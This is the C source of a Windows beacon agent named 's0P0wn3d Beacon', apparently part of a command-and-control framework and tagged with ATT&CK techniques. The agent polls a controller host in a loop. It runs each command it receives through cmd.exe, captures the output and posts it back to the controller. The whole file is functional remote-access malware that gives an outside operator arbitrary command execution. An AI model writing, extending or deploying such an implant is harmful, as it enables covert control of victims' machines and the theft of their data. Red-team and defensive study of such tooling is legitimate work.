/*
 * agent/main.c — s0P0wn3d Beacon (M0)
 *
 * Windows agent that polls the controller every POLL_INTERVAL seconds.
 * On each poll:
 *   1. GET /ping → receives {"cmd": "..."}
 *   2. Executes the command via CreateProcessW
 *   3. POST /result → sends {"output": "..."}
 *
 * Build: x86_64-w64-mingw32-gcc (MinGW-w64)
 * ATT&CK: T1059.003 (Windows Command Shell), T1071.001 (Web Protocols)
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <winsock2.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "../shared/protocol.h"
#include "../shared/http.h"
#include "../shared/cJSON.h"

#pragma comment(lib, "ws2_32.lib")

/* ── Command execution ─────────────────────────────────────────────── */

/*
 * Execute a command via cmd.exe /c and capture stdout.
 * Returns 0 on success, -1 on failure.
 */
static int exec_command(const char *cmd, char *output, size_t output_size)
{
    /* Build the full command line: cmd.exe /c <cmd> */
    wchar_t wcmd[2048];
    swprintf(wcmd, 2048, L"cmd.exe /c %s 2>&1", cmd);

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    /* Create pipes for stdout */
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE read_pipe = NULL, write_pipe = NULL;
    if (!CreatePipe(&read_pipe, &write_pipe, &sa, 0))
        return -1;

    si.hStdOutput = write_pipe;
    si.hStdError  = write_pipe;
    si.dwFlags    = STARTF_USESTDHANDLES;

    if (!CreateProcessW(NULL, wcmd, NULL, NULL, TRUE,
                        0, NULL, NULL, &si, &pi)) {
        CloseHandle(read_pipe);
        CloseHandle(write_pipe);
        return -1;
    }

    CloseHandle(write_pipe);

    /* Read from pipe */
    size_t total = 0;
    char chunk[512];
    while (total < output_size - 1) {
        DWORD bytes_read = 0;
        if (!ReadFile(read_pipe, chunk, sizeof(chunk) - 1, &bytes_read, NULL)
            || bytes_read == 0)
            break;
        memcpy(output + total, chunk, bytes_read);
        total += bytes_read;
    }
    output[total] = '\0';

    /* Cleanup */
    WaitForSingleObject(pi.hProcess, 10000); /* 10s timeout */
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(read_pipe);

    return 0;
}

/* ── Beacon loop ───────────────────────────────────────────────────── */

static void beacon_loop(void)
{
    char resp_buf[MAX_OUTPUT_LEN];
    char output_buf[MAX_OUTPUT_LEN];
    char post_body[MAX_OUTPUT_LEN + 256];

    int poll_count = 0;

    for (;;) {
        poll_count++;

        /* 1. Poll controller */
        long len = http_get(C2_HOST, C2_PORT, EP_PING, resp_buf, sizeof(resp_buf));
        if (len <= 0) {
            fprintf(stderr, "[agent] poll #%d: no response from controller\n", poll_count);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        /* 2. Parse JSON: {"cmd": "..."} */
        cJSON *root = cJSON_Parse(resp_buf);
        if (!root) {
            fprintf(stderr, "[agent] poll #%d: invalid JSON\n", poll_count);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        cJSON *cmd_json = cJSON_GetObjectItem(root, "cmd");
        if (!cJSON_IsString(cmd_json) || cmd_json->valuestring[0] == '\0') {
            /* No command pending — just heartbeat */
            cJSON_Delete(root);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        const char *cmd = cmd_json->valuestring;
        printf("[agent] poll #%d: executing '%s'\n", poll_count, cmd);

        /* 3. Execute command */
        output_buf[0] = '\0';
        if (exec_command(cmd, output_buf, sizeof(output_buf)) != 0) {
            strncpy(output_buf, "exec_error", sizeof(output_buf) - 1);
        }

        /* 4. POST result */
        cJSON *result = cJSON_CreateObject();
        cJSON_AddStringToObject(result, "output", output_buf);
        cJSON_AddStringToObject(result, "session", SESSION_ID);
        char *post_str = cJSON_PrintUnformatted(result);
        snprintf(post_body, sizeof(post_body), "%s", post_str);

        char post_resp[256];
        http_post(C2_HOST, C2_PORT, EP_RESULT, post_body, post_resp, sizeof(post_resp));
        printf("[agent] poll #%d: result sent (%zu bytes)\n", poll_count, strlen(output_buf));

        free(post_str);
        cJSON_Delete(result);
        cJSON_Delete(root);

        /* 5. Sleep before next poll */
        Sleep(POLL_INTERVAL * 1000);
    }
}

/* ── Entry point ───────────────────────────────────────────────────── */

int main(void)
{
    /* Winsock init */
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        fprintf(stderr, "[agent] WSAStartup failed\n");
        return 1;
    }

    printf("[agent] s0P0wn3d beacon started (polling %s:%d every %ds)\n",
           C2_HOST, C2_PORT, POLL_INTERVAL);

    beacon_loop();

    WSACleanup();
    return 0;
}